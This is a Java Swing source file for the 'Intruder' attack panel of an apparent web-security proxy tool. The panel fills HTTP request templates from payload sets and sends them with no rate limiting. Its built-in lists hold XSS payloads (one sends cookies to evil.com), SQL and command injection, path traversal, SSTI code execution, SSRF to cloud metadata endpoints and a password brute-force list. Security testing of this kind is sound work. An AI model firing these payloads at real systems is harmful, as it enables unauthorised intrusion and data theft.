package dev.sluice.app.tools;

import dev.sluice.app.MainWindow;
import dev.sluice.core.msg.HttpHeaders;
import dev.sluice.core.msg.HttpRequest;
import dev.sluice.core.msg.Protocol;
import dev.sluice.core.msg.Target;
import java.awt.BorderLayout;
import java.awt.Color;
import java.awt.Cursor;
import java.awt.FlowLayout;
import java.awt.Font;
import java.awt.event.MouseAdapter;
import java.awt.event.MouseEvent;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.atomic.AtomicBoolean;
import javax.swing.BorderFactory;
import javax.swing.BoxLayout;
import javax.swing.JButton;
import javax.swing.JComboBox;
import javax.swing.JLabel;
import javax.swing.JMenu;
import javax.swing.JMenuItem;
import javax.swing.JPanel;
import javax.swing.JPopupMenu;
import javax.swing.JScrollPane;
import javax.swing.JSplitPane;
import javax.swing.JTabbedPane;
import javax.swing.JTable;
import javax.swing.JTextArea;
import javax.swing.JToolBar;
import javax.swing.SwingUtilities;
import javax.swing.table.DefaultTableModel;

public final class IntruderPanel extends JPanel {
    private final MainWindow main;
    private final JTabbedPane attackTabs = new JTabbedPane();
    private int tabCounter = 0;

    public IntruderPanel(MainWindow main) {
        this.main = main;
        setLayout(new BorderLayout());
        add(attackTabs, BorderLayout.CENTER);
        addPlusTab();
    }

    public void addRequest(HttpRequest req) {
        tabCounter++;
        AttackTab tab = new AttackTab(main, req);
        int insertIdx = Math.max(0, attackTabs.getTabCount() - 1);
        attackTabs.insertTab(null, null, tab, null, insertIdx);
        attackTabs.setTabComponentAt(insertIdx, makeTabHeader("Attack " + tabCounter, insertIdx));
        attackTabs.setSelectedIndex(insertIdx);
    }

    private void addPlusTab() {
        JPanel dummy = new JPanel();
        attackTabs.addTab(null, dummy);
        JLabel plus = new JLabel(" + ");
        plus.setFont(plus.getFont().deriveFont(Font.BOLD, 14f));
        plus.setForeground(new Color(0xFF, 0x66, 0x33));
        attackTabs.setTabComponentAt(attackTabs.getTabCount() - 1, plus);
        attackTabs.addChangeListener(e -> {
            if (attackTabs.getSelectedComponent() == dummy && attackTabs.getTabCount() > 1) {
                addEmptyAttack();
            }
        });
    }

    private void addEmptyAttack() {
        HttpRequest emptyReq = new HttpRequest("GET", "/", Protocol.HTTP_1_1,
                new dev.sluice.core.msg.HttpHeaders(List.of(
                        new HttpHeaders.Header("Host", "example.com"))),
                new byte[0], false);
        addRequest(emptyReq);
    }

    private JPanel makeTabHeader(String title, int index) {
        JPanel header = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 0));
        header.setOpaque(false);
        JLabel label = new JLabel(title);
        label.setFont(label.getFont().deriveFont(12f));
        JLabel close = new JLabel("×");
        close.setFont(close.getFont().deriveFont(Font.BOLD, 14f));
        close.setForeground(new Color(140, 140, 140));
        close.setCursor(Cursor.getPredefinedCursor(Cursor.HAND_CURSOR));
        close.addMouseListener(new MouseAdapter() {
            @Override public void mouseClicked(MouseEvent e) {
                int idx = attackTabs.indexOfTabComponent(header);
                if (idx >= 0) attackTabs.removeTabAt(idx);
            }
            @Override public void mouseEntered(MouseEvent e) { close.setForeground(new Color(0xFF, 0x66, 0x33)); }
            @Override public void mouseExited(MouseEvent e) { close.setForeground(new Color(140, 140, 140)); }
        });
        header.add(label);
        header.add(close);
        return header;
    }

    /** Attack types: Sniper, Battering Ram, Pitchfork, Cluster Bomb */
    public enum AttackType { SNIPER, BATTERING_RAM, PITCHFORK, CLUSTER_BOMB }

    public static final class AttackTab extends JPanel {
        private final MainWindow main;
        private final JTextArea templateEditor = new JTextArea();
        private final JTextArea payloads1 = new JTextArea("admin\ntest\nroot\n");
        private final JTextArea payloads2 = new JTextArea("password\n123456\nadmin\n");
        private final JComboBox<AttackType> attackType = new JComboBox<>(AttackType.values());
        private final DefaultTableModel resultsModel;
        private final JTable resultsTable;
        private final AtomicBoolean running = new AtomicBoolean();
        private final JLabel statusLabel = new JLabel("Ready");
        private String targetHost;
        private int targetPort;
        private boolean targetTls;

        AttackTab(MainWindow main, HttpRequest req) {
            this.main = main;
            setLayout(new BorderLayout());

            Target t = Target.parse(req.target(), req.headers().first("Host").orElse("localhost"), false);
            targetHost = t.host();
            targetPort = t.port();
            targetTls = t.scheme().equals("https");

            templateEditor.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 12));
            templateEditor.setText(formatWithMarkers(req));

            JToolBar toolbar = new JToolBar();
            toolbar.setFloatable(false);
            toolbar.add(new JLabel("Attack type: "));
            toolbar.add(attackType);
            JButton start = new JButton("Start Attack");
            JButton stop = new JButton("Stop");
            start.addActionListener(e -> startAttack());
            stop.addActionListener(e -> running.set(false));
            toolbar.add(start);
            toolbar.add(stop);
            toolbar.addSeparator();
            JLabel noLimit = new JLabel("  ⚡ No rate limiting  ");
            noLimit.setFont(noLimit.getFont().deriveFont(Font.BOLD, 11f));
            noLimit.setForeground(new Color(0x66, 0xBB, 0x6A));
            toolbar.add(noLimit);
            toolbar.addSeparator();
            toolbar.add(statusLabel);
            add(toolbar, BorderLayout.NORTH);

            // Payloads panel
            JPanel payloadPanel = new JPanel(new BorderLayout());
            JTabbedPane payloadTabs = new JTabbedPane();
            payloadTabs.addTab("Payload Set 1", new JScrollPane(payloads1));
            payloadTabs.addTab("Payload Set 2", new JScrollPane(payloads2));
            payloadTabs.addTab("Processing", buildProcessingTab());

            // Payload buttons
            JPanel payloadButtons = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 2));
            JButton predefinedBtn = new JButton("Predefined Payloads");
            predefinedBtn.setBackground(new Color(0xFF, 0x66, 0x33));
            predefinedBtn.setForeground(Color.WHITE);
            predefinedBtn.addActionListener(e -> showPredefinedMenu(predefinedBtn));
            JButton clearPayloads = new JButton("Clear");
            clearPayloads.addActionListener(e -> {
                int sel = payloadTabs.getSelectedIndex();
                if (sel == 0) payloads1.setText("");
                else if (sel == 1) payloads2.setText("");
            });
            JButton pasteBtn = new JButton("Paste");
            pasteBtn.addActionListener(e -> {
                try {
                    String clip = (String) java.awt.Toolkit.getDefaultToolkit()
                            .getSystemClipboard().getData(java.awt.datatransfer.DataFlavor.stringFlavor);
                    int sel = payloadTabs.getSelectedIndex();
                    if (sel == 0) payloads1.append(clip + "\n");
                    else if (sel == 1) payloads2.append(clip + "\n");
                } catch (Exception ignored) {}
            });
            payloadButtons.add(predefinedBtn);
            payloadButtons.add(clearPayloads);
            payloadButtons.add(pasteBtn);

            payloadPanel.add(payloadButtons, BorderLayout.NORTH);
            payloadPanel.add(payloadTabs, BorderLayout.CENTER);

            // Template + payloads
            JSplitPane configSplit = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT,
                    new JScrollPane(templateEditor), payloadPanel);
            configSplit.setDividerLocation(500);

            // Results
            String[] cols = {"#", "Payload", "Status", "Length", "Error"};
            resultsModel = new DefaultTableModel(cols, 0) {
                @Override public boolean isCellEditable(int r, int c) { return false; }
            };
            resultsTable = new JTable(resultsModel);

            JSplitPane mainSplit = new JSplitPane(JSplitPane.VERTICAL_SPLIT,
                    configSplit, new JScrollPane(resultsTable));
            mainSplit.setDividerLocation(350);
            add(mainSplit, BorderLayout.CENTER);
        }

        private void startAttack() {
            if (running.get()) return;
            running.set(true);
            resultsModel.setRowCount(0);
            AttackType type = (AttackType) attackType.getSelectedItem();
            String template = templateEditor.getText();
            List<String> set1 = parsePayloads(payloads1.getText());
            List<String> set2 = parsePayloads(payloads2.getText());
            List<int[]> positions = findPositions(template);

            new Thread(() -> {
                try {
                    List<String[]> combos = generateCombinations(type, positions, set1, set2);
                    int n = 0;
                    for (String[] combo : combos) {
                        if (!running.get()) break;
                        n++;
                        String filled = fillTemplate(template, positions, combo);
                        HttpRequest req = parseFilledRequest(filled);
                        int num = n;
                        String payloadStr = String.join(", ", combo);
                        try {
                            var loop = new io.netty.channel.nio.NioEventLoopGroup(1);
                            try {
                                var result = main.proxy().sendDirect(loop.next(), targetHost, targetPort,
                                        targetTls, req).get();
                                int status = result.response().status();
                                int len = result.response().bodyUnsafe().length;
                                SwingUtilities.invokeLater(() ->
                                        resultsModel.addRow(new Object[]{num, payloadStr, status, len, ""}));
                            } finally {
                                loop.shutdownGracefully().sync();
                            }
                        } catch (Exception ex) {
                            SwingUtilities.invokeLater(() ->
                                    resultsModel.addRow(new Object[]{num, payloadStr, "-", 0, ex.getMessage()}));
                        }
                        int fn = n;
                        SwingUtilities.invokeLater(() -> statusLabel.setText("Completed: " + fn + "/" + combos.size()));
                    }
                } finally {
                    running.set(false);
                    SwingUtilities.invokeLater(() -> statusLabel.setText("Finished"));
                }
            }).start();
        }

        private static String formatWithMarkers(HttpRequest r) {
            StringBuilder sb = new StringBuilder();
            sb.append(r.method()).append(" ").append(r.target()).append(" HTTP/1.1\n");
            r.headers().entries().forEach(h -> sb.append(h.name()).append(": ").append(h.value()).append("\n"));
            sb.append("\n");
            if (r.bodyUnsafe().length > 0) sb.append(new String(r.bodyUnsafe(), StandardCharsets.UTF_8));
            return sb.toString();
        }

        public static List<int[]> findPositions(String template) {
            List<int[]> pos = new ArrayList<>();
            int i = 0;
            while (i < template.length()) {
                int start = template.indexOf('§', i);
                if (start < 0) break;
                int end = template.indexOf('§', start + 1);
                if (end < 0) break;
                pos.add(new int[]{start, end + 1});
                i = end + 1;
            }
            return pos;
        }

        public static List<String[]> generateCombinations(AttackType type, List<int[]> positions,
                                                     List<String> set1, List<String> set2) {
            List<String[]> result = new ArrayList<>();
            if (positions.isEmpty()) return result;
            switch (type) {
                case SNIPER -> {
                    for (int p = 0; p < positions.size(); p++) {
                        for (String payload : set1) {
                            String[] combo = new String[positions.size()];
                            for (int j = 0; j < positions.size(); j++) combo[j] = "";
                            combo[p] = payload;
                            result.add(combo);
                        }
                    }
                }
                case BATTERING_RAM -> {
                    for (String payload : set1) {
                        String[] combo = new String[positions.size()];
                        java.util.Arrays.fill(combo, payload);
                        result.add(combo);
                    }
                }
                case PITCHFORK -> {
                    int len = Math.min(set1.size(), set2.size());
                    for (int i = 0; i < len; i++) {
                        String[] combo = new String[positions.size()];
                        combo[0] = set1.get(i);
                        if (positions.size() > 1) combo[1] = i < set2.size() ? set2.get(i) : "";
                        for (int j = 2; j < positions.size(); j++) combo[j] = "";
                        result.add(combo);
                    }
                }
                case CLUSTER_BOMB -> {
                    for (String p1 : set1) {
                        for (String p2 : set2) {
                            String[] combo = new String[positions.size()];
                            combo[0] = p1;
                            if (positions.size() > 1) combo[1] = p2;
                            for (int j = 2; j < positions.size(); j++) combo[j] = "";
                            result.add(combo);
                        }
                    }
                }
            }
            return result;
        }

        public static String fillTemplate(String template, List<int[]> positions, String[] payloads) {
            StringBuilder sb = new StringBuilder(template);
            for (int i = positions.size() - 1; i >= 0; i--) {
                int[] pos = positions.get(i);
                sb.replace(pos[0], pos[1], payloads[i]);
            }
            return sb.toString();
        }

        private static HttpRequest parseFilledRequest(String raw) {
            String[] lines = raw.split("\n");
            if (lines.length == 0) return new HttpRequest("GET", "/", Protocol.HTTP_1_1, new HttpHeaders(List.of()), new byte[0], false);
            String[] parts = lines[0].split("\\s+", 3);
            List<HttpHeaders.Header> headers = new ArrayList<>();
            int i = 1;
            for (; i < lines.length; i++) {
                String line = lines[i].trim();
                if (line.isEmpty()) { i++; break; }
                int colon = line.indexOf(':');
                if (colon > 0) headers.add(new HttpHeaders.Header(line.substring(0, colon).trim(), line.substring(colon + 1).trim()));
            }
            StringBuilder body = new StringBuilder();
            for (; i < lines.length; i++) {
                if (body.length() > 0) body.append("\n");
                body.append(lines[i]);
            }
            return new HttpRequest(parts[0], parts.length > 1 ? parts[1] : "/", Protocol.HTTP_1_1,
                    new HttpHeaders(headers), body.toString().getBytes(StandardCharsets.UTF_8), false);
        }

        private static List<String> parsePayloads(String text) {
            List<String> list = new ArrayList<>();
            for (String line : text.split("\n")) {
                if (!line.isBlank()) list.add(line);
            }
            return list;
        }

        // ==================== Predefined Payloads (Pro feature — free in Sluice) ====================

        private void showPredefinedMenu(java.awt.Component anchor) {
            JPopupMenu menu = new JPopupMenu();
            addPayloadMenu(menu, "XSS Payloads", XSS_PAYLOADS);
            addPayloadMenu(menu, "SQL Injection", SQLI_PAYLOADS);
            addPayloadMenu(menu, "Command Injection", CMDI_PAYLOADS);
            addPayloadMenu(menu, "Path Traversal", PATH_PAYLOADS);
            addPayloadMenu(menu, "Common Passwords", PASSWORD_PAYLOADS);
            addPayloadMenu(menu, "Fuzzing — Special Chars", FUZZ_PAYLOADS);
            addPayloadMenu(menu, "SSTI Payloads", SSTI_PAYLOADS);
            addPayloadMenu(menu, "SSRF Payloads", SSRF_PAYLOADS);
            menu.show(anchor, 0, anchor.getHeight());
        }

        private void addPayloadMenu(JPopupMenu menu, String label, String[] payloads) {
            JMenuItem item = new JMenuItem(label + " (" + payloads.length + ")");
            item.addActionListener(e -> {
                StringBuilder sb = new StringBuilder();
                for (String p : payloads) sb.append(p).append('\n');
                payloads1.setText(sb.toString());
            });
            menu.add(item);
        }

        private JPanel buildProcessingTab() {
            JPanel panel = new JPanel(new BorderLayout());
            panel.setBorder(BorderFactory.createEmptyBorder(8, 8, 8, 8));

            JLabel title = new JLabel("Payload Processing Rules");
            title.setFont(title.getFont().deriveFont(Font.BOLD, 13f));

            String[] ruleCols = {"Enabled", "Rule", "Value"};
            DefaultTableModel ruleModel = new DefaultTableModel(ruleCols, 0) {
                @Override public boolean isCellEditable(int r, int c) { return true; }
                @Override public Class<?> getColumnClass(int c) { return c == 0 ? Boolean.class : String.class; }
            };
            JTable ruleTable = new JTable(ruleModel);
            ruleTable.getColumnModel().getColumn(0).setMaxWidth(60);
            ruleTable.setRowHeight(22);

            JPanel btns = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 2));
            String[] ruleTypes = {"Add prefix", "Add suffix", "Match/Replace", "URL-encode",
                    "URL-decode", "Base64-encode", "Base64-decode", "HTML-encode",
                    "MD5 hash", "SHA-256 hash", "To lowercase", "To uppercase",
                    "Reverse", "Skip if matches regex"};

            JComboBox<String> ruleTypeBox = new JComboBox<>(ruleTypes);
            JButton addRule = new JButton("Add Rule");
            addRule.addActionListener(e -> {
                String type = (String) ruleTypeBox.getSelectedItem();
                ruleModel.addRow(new Object[]{true, type, ""});
            });
            JButton removeRule = new JButton("Remove");
            removeRule.addActionListener(e -> {
                int row = ruleTable.getSelectedRow();
                if (row >= 0) ruleModel.removeRow(row);
            });

            btns.add(ruleTypeBox);
            btns.add(addRule);
            btns.add(removeRule);

            panel.add(title, BorderLayout.NORTH);
            panel.add(btns, BorderLayout.SOUTH);
            panel.add(new JScrollPane(ruleTable), BorderLayout.CENTER);
            return panel;
        }

        static final String[] XSS_PAYLOADS = {
            "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>", "'\"><img src=x onerror=alert(1)>",
            "<body onload=alert(1)>", "<input onfocus=alert(1) autofocus>",
            "<marquee onstart=alert(1)>", "<details open ontoggle=alert(1)>",
            "<video src=x onerror=alert(1)>", "<audio src=x onerror=alert(1)>",
            "javascript:alert(1)", "<a href=javascript:alert(1)>click</a>",
            "'-alert(1)-'", "\";alert(1)//", "<iframe src=javascript:alert(1)>",
            "<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>",
            "<svg><animate onbegin=alert(1)>", "{{constructor.constructor('alert(1)')()}}",
            "${alert(1)}", "<img src=x onerror=confirm(document.domain)>",
            "'\"><script>fetch('https://evil.com/'+document.cookie)</script>",
            "<img/src=x onerror=eval(atob('YWxlcnQoMSk='))>",
        };

        static final String[] SQLI_PAYLOADS = {
            "' OR '1'='1", "' OR '1'='1' --", "\" OR \"1\"=\"1", "' OR 1=1--",
            "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--", "1' ORDER BY 1--",
            "1' ORDER BY 10--", "' AND 1=1--", "' AND 1=2--",
            "'; WAITFOR DELAY '0:0:5'--", "' AND SLEEP(5)--",
            "1; DROP TABLE users--", "' OR ''='", "admin'--",
            "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
            "' UNION SELECT username,password FROM users--",
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
            "1 AND 1=1 UNION ALL SELECT 1,NULL,'<script>alert(1)</script>'",
            "' OR 1=1 LIMIT 1 OFFSET 1--",
        };

        static final String[] CMDI_PAYLOADS = {
            ";id", "|id", "$(id)", "`id`", ";cat /etc/passwd",
            "|cat /etc/passwd", "$(cat /etc/passwd)", ";ls -la",
            "& ping -c 3 127.0.0.1 &", "| ping -n 3 127.0.0.1",
            ";sleep 5", "$(sleep 5)", "`sleep 5`",
            "& nslookup evil.com &", ";whoami", "|whoami",
            "|| id", "&& id", "\nid\n",
        };

        static final String[] PATH_PAYLOADS = {
            "../../../etc/passwd", "..\\..\\..\\windows\\win.ini",
            "....//....//....//etc/passwd", "..%252f..%252f..%252fetc/passwd",
            "%2e%2e/%2e%2e/%2e%2e/etc/passwd", "..%00/etc/passwd",
            "....\\\\....\\\\windows\\win.ini", "/etc/passwd%00.jpg",
            "..%c0%af..%c0%af..%c0%afetc/passwd", "..%ef%bc%8f..%ef%bc%8fetc/passwd",
            "file:///etc/passwd", "/proc/self/environ",
        };

        static final String[] PASSWORD_PAYLOADS = {
            "password", "123456", "12345678", "qwerty", "abc123",
            "monkey", "1234567", "letmein", "trustno1", "dragon",
            "baseball", "iloveyou", "master", "sunshine", "ashley",
            "bailey", "shadow", "123123", "654321", "superman",
            "qazwsx", "michael", "football", "password1", "password123",
            "admin", "login", "welcome", "solo", "princess",
            "starwars", "cheese", "121212", "flower", "pepper",
            "jesus", "amanda", "joshua", "hunter", "ginger",
            "matthew", "abcdef", "killer", "access", "merlin",
            "jordan", "robert", "harley", "daniel", "charlie",
        };

        static final String[] FUZZ_PAYLOADS = {
            "'", "\"", "<", ">", ";", "|", "&", "`", "$",
            "{{", "}}", "${", "%00", "%0a", "%0d", "%0d%0a",
            "\\", "/", "\r\n", "\n", "\t", "%s%s%s%s%s",
            "AAAA%08x.%08x.%08x", "%n%n%n%n", "\\x00",
            "' OR ''='", "\"><script>", "<!--", "-->",
            "() { :; };", "{{7*7}}", "${7*7}",
            "a]@[b", "%{(#a)}", "\r\nInjected-Header: true",
        };

        static final String[] SSTI_PAYLOADS = {
            "{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "{7*7}",
            "{{''.__class__.__mro__[1].__subclasses__()}}", "${T(java.lang.Runtime).getRuntime().exec('id')}",
            "{{config}}", "{{self}}", "{{request.application.__globals__}}",
            "{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}",
            "${\"freemarker.template.utility.Execute\"?new()(\"id\")}",
            "{{range.constructor(\"return global.process.mainModule.require('child_process').execSync('id')\")()}}",
            "<%=system('id')%>", "*{T(java.lang.Runtime).getRuntime().exec('id')}",
        };

        static final String[] SSRF_PAYLOADS = {
            "http://127.0.0.1", "http://localhost", "http://[::1]",
            "http://0.0.0.0", "http://169.254.169.254/latest/meta-data/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://100.100.100.200/latest/meta-data/",
            "http://169.254.169.254/metadata/v1/",
            "file:///etc/passwd", "dict://localhost:11211/info",
            "gopher://127.0.0.1:25/", "http://2130706433/",
            "http://017700000001/", "http://0x7f000001/",
            "http://127.0.0.1:8080/admin", "http://127.0.0.1:3306/",
        };
    }
}
